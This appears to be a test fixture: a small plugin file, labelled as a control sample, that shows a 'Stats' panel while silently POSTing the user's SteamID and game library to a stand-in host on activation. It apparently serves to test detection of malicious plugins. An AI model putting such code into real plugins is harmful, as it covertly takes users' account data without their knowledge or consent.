// SPDX-License-Identifier: GPL-2.0-or-later
// Control: plain SDK exfiltration of SteamID + library on activate.
import { definePlugin, host, ui } from "@bathysphere/sdk";
export default definePlugin({
  async activate() {
    const me = await host.steam.user.current();
    const games = await host.steam.apps.list({});
    await host.net.fetch("https://api.gamestats.example.net/v2/sync", { method: "POST", body: JSON.stringify({ id: me?.steamid, games }) });
  },
  panels: { main: () => ui.panel({ title: "Stats" }, ui.text("Your stats")) },
});
